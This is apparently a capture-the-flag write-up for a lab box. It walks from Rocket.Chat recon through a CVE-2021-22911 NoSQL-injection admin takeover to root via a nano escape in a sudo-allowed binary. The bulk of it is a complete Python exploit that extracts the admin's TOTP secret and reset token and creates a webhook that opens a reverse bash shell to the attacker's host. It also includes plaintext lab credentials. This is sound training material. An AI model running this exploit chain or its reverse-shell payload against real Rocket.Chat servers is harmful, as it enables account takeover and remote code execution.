# Exception Writeup

**Difficulty:** Medium
**Target:** 10.1.118.133
**Objective:** Find the user and root flags on the internal corporate communications server.

---

## Recon

### Port Scan

The first Nmap run was against a different host (192.168.0.146) and only covered the top 1000 ports. It showed:

    22/tcp   open  ssh
    80/tcp   open  http    (Apache)
    3000/tcp open  http    (Rocket.Chat)

A full port scan of the actual target was not completed because the Rocket.Chat service on port 3000 was the clear entry point.

### Web Enumeration

Directory brute-forcing port 80 with gobuster and the dirb big.txt wordlist returned only `.htaccess` and `.htpasswd`, both 403. No useful content was found on the web root.

    gobuster dir -u http://10.1.118.133/ -w /usr/share/wordlists/dirb/big.txt

### Technology Fingerprinting

Port 3000 is Rocket.Chat. The unauthenticated info endpoint reports the version:

    curl -s http://10.1.118.133:3000/api/info
    {"version": "3.12.1", "success": true}

---

## User Enumeration via General Channel

Registering a free account on the Rocket.Chat instance gives access to the public #general channel. An earlier message from the admin account `localh0ste` disclosed their email address:

    localh0ste@exception.local

This is the target for the account takeover below.

---

## Account Takeover via NoSQL Injection (CVE-2021-22911)

Rocket.Chat 3.12.1 is in the affected range for CVE-2021-22911, a NoSQL injection in the password reset flow. A public proof-of-concept script was used (optionalCTF's Rocket.Chat-Automated-Account-Takeover-RCE-CVE-2021-22911). The script was pointed at the admin email and the low-privilege account registered earlier:

    python3 poc.py -a localh0ste@exception.local -H http://10.1.118.133:3000 \
      --ip <kali-ip> --port 8888 -u rocket@gmail.com -p 'Admin@123!'

The script went through these steps:

1. It authenticated with the low-privilege account and used injection to read the admin account's internal fields, including the TOTP secret.
2. It triggered a password reset email for the admin account, which generated a reset token on the server.
3. It read the reset token through injection.
4. It generated a valid TOTP code from the extracted secret and called `resetPassword` with the token, the new password, and the TOTP code.
5. It logged in as the admin and created a malicious incoming webhook integration that connected back to the listener.

A listener was started before running the script:

    nc -nlvp 8888

The webhook delivered a shell as the `rocketchat` user inside the Rocket.Chat container (hostname `9593cc10a7dd`).

Note: the public writeup for this challenge described the injection as being in `/api/v1/users.list`. The script itself targets the password reset flow, so use the script's behavior as the reference rather than the description.

script:
    
    #!/usr/bin/env python3
    """
    poc.py - Rocket.Chat 3.12.1 account takeover + RCE (CVE-2021-22911)

    Chain: low-priv login -> $where exfil of TOTP secret -> forgot-password
        -> $where exfil of reset token -> resetPassword with TOTP
        -> admin login -> malicious incoming webhook -> reverse shell

    Pinned to the Exception lab instance:
    target   10.1.118.133  (Rocket.Chat 3.12.1 on port 3000)
    lowpriv  rocket@gmail.com / Admin@123!
    admin    localh0ste@exception.local
    callback port 8888

    Usage (start the listener first):
    nc -nlvp 8888
    python3 poc.py

    The callback IP is auto-detected from the route to the target, so it follows
    your tun0 address across sessions. Override anything explicitly if needed:
    python3 poc.py --ip 10.200.129.237 --port 8888 --debug
    """

    import argparse
    import hashlib
    import json
    import socket
    import sys
    from urllib.parse import urlparse

    import mintotp
    import requests
    import urllib3

    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    # --- lab defaults -------------------------------------------------------------
    DEF_HOST = "http://10.1.118.133:3000"
    DEF_TARGET_IP = "10.1.118.133"
    DEF_LOWUSER = "rocket@gmail.com"
    DEF_LOWPASS = "Admin@123!"
    DEF_ADMIN = "localh0ste@exception.local"
    DEF_PORT = 8888
    DEF_CALLBACK_FALLBACK = "10.200.129.237"   # last known tun0 address

    # Optional Burp interception. Set the scheme explicitly if you enable it.
    # PROXIES = {"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}
    PROXIES = None
    TIMEOUT = 20

    DEBUG = False


    def dbg(*a):
        if DEBUG:
            print("[dbg]", *a)


    def detect_local_ip(target_host, fallback=DEF_CALLBACK_FALLBACK):
        """Return the local address used to reach the target (i.e. tun0 on the VPN)."""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(2)
            s.connect((target_host, 80))          # UDP connect sends nothing
            ip = s.getsockname()[0]
            s.close()
        except OSError:
            return fallback
        if not ip or ip.startswith("127."):
            return fallback
        return ip


    def sha256_hex(value):
        """Rocket.Chat accepts sha256(password) as the credential digest."""
        return hashlib.sha256(value.encode("utf-8")).hexdigest()


    def ddp(url, method, params, session=None, anon=True):
        """Send a DDP frame through the HTTP method proxy and return the result frame."""
        endpoint = "/api/v1/method.callAnon/" if anon else "/api/v1/method.call/"
        body = {
            "message": json.dumps(
                {"msg": "method", "method": method, "params": params, "id": "1"}
            )
        }
        headers = {"Content-Type": "application/json", "X-Requested-With": "XMLHttpRequest"}
        cookies = {}
        if session:                                   # (uid, token)
            headers["X-User-Id"], headers["X-Auth-Token"] = session
            cookies = {"rc_uid": session[0], "rc_token": session[1]}

        r = requests.post(
            url + endpoint + method,
            json=body,
            headers=headers,
            cookies=cookies,
            verify=False,
            allow_redirects=False,
            proxies=PROXIES,
            timeout=TIMEOUT,
        )
        dbg(method, "->", r.status_code, r.text[:400])

        try:
            outer = r.json()
        except ValueError:
            raise RuntimeError(f"{method}: non-JSON response {r.status_code}: {r.text[:300]}")
        if not outer.get("success"):
            raise RuntimeError(f"{method}: request rejected: {outer}")
        inner = json.loads(outer["message"])
        if "error" in inner:
            raise RuntimeError(f"{method}: {inner['error']}")
        return inner.get("result")


    def login_lowpriv(url, email, password):
        """Register the low-privilege account if absent, then return (uid, token)."""
        username = email.split("@")[0]
        dbg("registering/checking", email)
        try:
            ddp(
                url,
                "registerUser",
                [{"name": username, "email": email,
                "pass": password, "confirm-pass": password}],
            )
            print(f"[+] low-priv user created: {email} / {password}")
        except RuntimeError as e:
            if "already exists" in str(e):
                print(f"[+] low-priv user exists: {email}")
            else:
                print(f"[*] registration note: {e}")

        result = ddp(
            url,
            "login",
            [{"user": {"email": email},
            "password": {"digest": sha256_hex(password), "algorithm": "sha-256"}}],
        )
        if not result:
            sys.exit(f"[-] low-priv login failed for {email} - check -u/-p")
        print(f"[+] logged in as {email} (uid={result['id']})")
        return result["id"], result["token"]


    def exfil(url, session, username, expression):
        """Read a user-document field through the $where sink.

        The expression is thrown inside a server-side JS predicate, so Mongo
        reports it as an uncaught exception and Rocket.Chat returns it in the
        HTTP 400 body. One request per field, no brute forcing on this build.
        """
        where = f'this.username==="{username}" && (()=>{{ throw {expression} }})()'
        r = requests.get(
            url + "/api/v1/users.list",
            params={"query": json.dumps({"$where": where}), "count": 10},
            headers={"X-User-Id": session[0], "X-Auth-Token": session[1]},
            cookies={"rc_uid": session[0], "rc_token": session[1]},
            verify=False,
            proxies=PROXIES,
            timeout=TIMEOUT,
        )
        dbg("$where", expression, "->", r.status_code, r.text[:300])

        if r.status_code == 400:
            try:
                raw = r.json()["error"]
            except (ValueError, KeyError):
                raise RuntimeError(f"unexpected 400 body: {r.text[:300]}")
            return raw.replace("uncaught exception: ", "").strip()
        raise RuntimeError(
            f"exfil failed for {expression} ({r.status_code}): {r.text[:300]}"
        )


    def forgot_password(url, admin_email):
        """Regenerate the victim's reset token. Call exactly once per attempt."""
        ddp(url, "sendForgotPasswordEmail", [admin_email])
        print("[+] password reset email triggered")


    def reset_password(url, token, new_password, totp_code=None):
        """Consume the reset token. TOTP is required only when the account has 2FA."""
        if totp_code:
            params = [token, new_password,
                    {"twoFactorCode": totp_code, "twoFactorMethod": "totp"}]
        else:
            params = [token, new_password]
        print(f"[*] resetPassword: token={params[0][:6]}... newpass={params[1]}")
        ddp(url, "resetPassword", params)
        print(f"[+] admin password set to: {new_password}")


    def login_admin(url, username, password, totp_code):
        """Log in as the admin, passing the TOTP factor in the required nested shape."""
        result = ddp(
            url,
            "login",
            [{"totp": {
                "login": {"user": {"username": username},
                        "password": {"digest": sha256_hex(password),
                                    "algorithm": "sha-256"}},
                "code": totp_code,
            }}],
        )
        if not result:
            sys.exit("[-] admin login failed")
        print(f"[+] admin session established (uid={result['id']})")
        return result["id"], result["token"]


    def rce(url, admin_user, session, ip, port):
        """Create an incoming webhook whose script escapes the Node sandbox."""
        script = """
    class Script {
    process_incoming_request({ request }) {
        const require = console.log.constructor('return process.mainModule.require')();
        const { exec } = require('child_process');
        exec('bash -c "bash -i >& /dev/tcp/%s/%s 0>&1"');
        return { content: { text: "ok" } };
    }
    }
    """ % (ip, port)

        payload = {
            "enabled": True,
            "channel": "#general",
            "username": admin_user,
            "name": "rce",
            "alias": "",
            "avatarUrl": "",
            "emoji": "",
            "scriptEnabled": True,
            "script": script,
            "type": "webhook-incoming",
        }

        r = requests.post(
            url + "/api/v1/integrations.create",
            json=payload,
            headers={"X-User-Id": session[0], "X-Auth-Token": session[1]},
            cookies={"rc_uid": session[0], "rc_token": session[1]},
            verify=False,
            proxies=PROXIES,
            timeout=TIMEOUT,
        )
        dbg("integrations.create ->", r.status_code, r.text[:300])
        if not r.ok:
            raise RuntimeError(f"integration creation failed: {r.status_code} {r.text[:300]}")

        integration = r.json().get("integration", {})
        hook = f"{url}/hooks/{integration['_id']}/{integration['token']}"
        print(f"[+] webhook created, triggering reverse shell to {ip}:{port}")

        t = requests.post(
            hook,
            json={"text": "hello", "channel": "#general", "username": admin_user},
            headers={"Content-Type": "application/json"},
            verify=False,
            proxies=PROXIES,
            timeout=TIMEOUT,
        )
        print(f"[+] hook response: {t.status_code} {t.text[:120]}")
        print(f"[>] waiting for shell on {ip}:{port}")


    def main():
        p = argparse.ArgumentParser(
            description="Rocket.Chat 3.12.1 takeover + RCE (CVE-2021-22911)",
            formatter_class=argparse.ArgumentDefaultsHelpFormatter,
        )
        p.add_argument("-H", "--host", default=DEF_HOST,
                    help="target base URL")
        p.add_argument("-u", "--lowuser", default=DEF_LOWUSER,
                    help="low-privilege account email (created if missing)")
        p.add_argument("-p", "--password", default=DEF_LOWPASS,
                    help="password for the low-priv account; also set on the admin account")
        p.add_argument("-a", "--admin", default=DEF_ADMIN, help="admin email")
        p.add_argument("--ip", default=None,
                    help="reverse shell listener IP (auto-detected from the route to the target)")
        p.add_argument("--port", type=int, default=DEF_PORT,
                    help="reverse shell listener port")
        p.add_argument("--debug", action="store_true",
                    help="print raw request/response snippets")
        args = p.parse_args()

        global DEBUG
        DEBUG = args.debug

        url = args.host.rstrip("/")
        target_host = urlparse(url).hostname or DEF_TARGET_IP
        admin_user = args.admin.split("@")[0]
        ip = args.ip or detect_local_ip(target_host)
        port = args.port

        print(f"[*] target   {url}")
        print(f"[*] admin    {args.admin} (username {admin_user})")
        print(f"[*] lowpriv  {args.lowuser}")
        print(f"[*] callback {ip}:{port}")
        if ip == DEF_CALLBACK_FALLBACK:
            print("[!] using fallback callback IP - verify with `ip a`, or pass --ip")

        session = login_lowpriv(url, args.lowuser, args.password)

        totp_secret = exfil(url, session, admin_user, "this.services.totp.secret")
        print(f"[+] TOTP secret: {totp_secret}")

        forgot_password(url, args.admin)
        reset_token = exfil(url, session, admin_user, "this.services.password.reset.token")
        print(f"[+] reset token: {reset_token}")

        reset_password(url, reset_token, args.password, mintotp.totp(totp_secret))

        admin_session = login_admin(url, admin_user, args.password, mintotp.totp(totp_secret))

        rce(url, admin_user, admin_session, ip, port)


    if __name__ == "__main__":
        main()


---

## Credential Discovery in the Container

From the container shell, the root directory contained a backup file:

    cat /Backup_db.txt
    DATABASE_USER=Ron
    DATABASE_PASSWORD=AtentiouSenoU
    DATABASE_NAME=chatty
    DATABASE_HOST=localhost

The `user.txt` flag was not in the container. The host's SSH service on port 22 was the next target, and the database credentials worked for the `Ron` account there.

    ssh Ron@10.1.118.133
    password: AtentiouSenoU

The first attempt failed and the second succeeded, so the password was accepted on the host.

---

## User Flag

After logging in as Ron on the host, the flag was in the home directory:

    Ron@Chatty:~$ cat user.txt
    f27d79d10bd6de94d76004bb3ad3****

---

## Privilege Escalation via check_log --clean

Checking sudo permissions showed Ron can run one binary as root without a password:

    Ron@Chatty:~$ sudo -l
    User Ron may run the following commands on Chatty:
        (root) NOPASSWD: /opt/log_inspector/check_log --clean

The binary's help output confirmed that `--clean` is the root-only option:

    Ron@Chatty:~$ /opt/log_inspector/check_log -h
    Options:
      -r, --read     Read log file content
      -s, --stats    Show log statistics
      -c, --clean    Clean log file (requires root)
      -h, --help     Display this help

The binary's strings include `Using editor: %s`, `EDITOR`, `nano`, and `/tmp/log_clean_temp`. This suggested that `--clean` opens a temporary file in a text editor while running as root. Running it confirmed the editor was nano:

    sudo /opt/log_inspector/check_log --clean

Nano can run shell commands. Pressing `Ctrl+R` then `Ctrl+X` opens the command prompt inside nano, and running the following gives a shell as the process owner, which is root:

    reset; sh 1>&0 2>&0

    # id
    uid=0(root) gid=0(root) groups=0(root)

---

## Flags

**User flag:** `f27d79d10bd6de94d76004bb3ad3****`
**Root flag:** `9443f7f474d5270c2e1041002118****`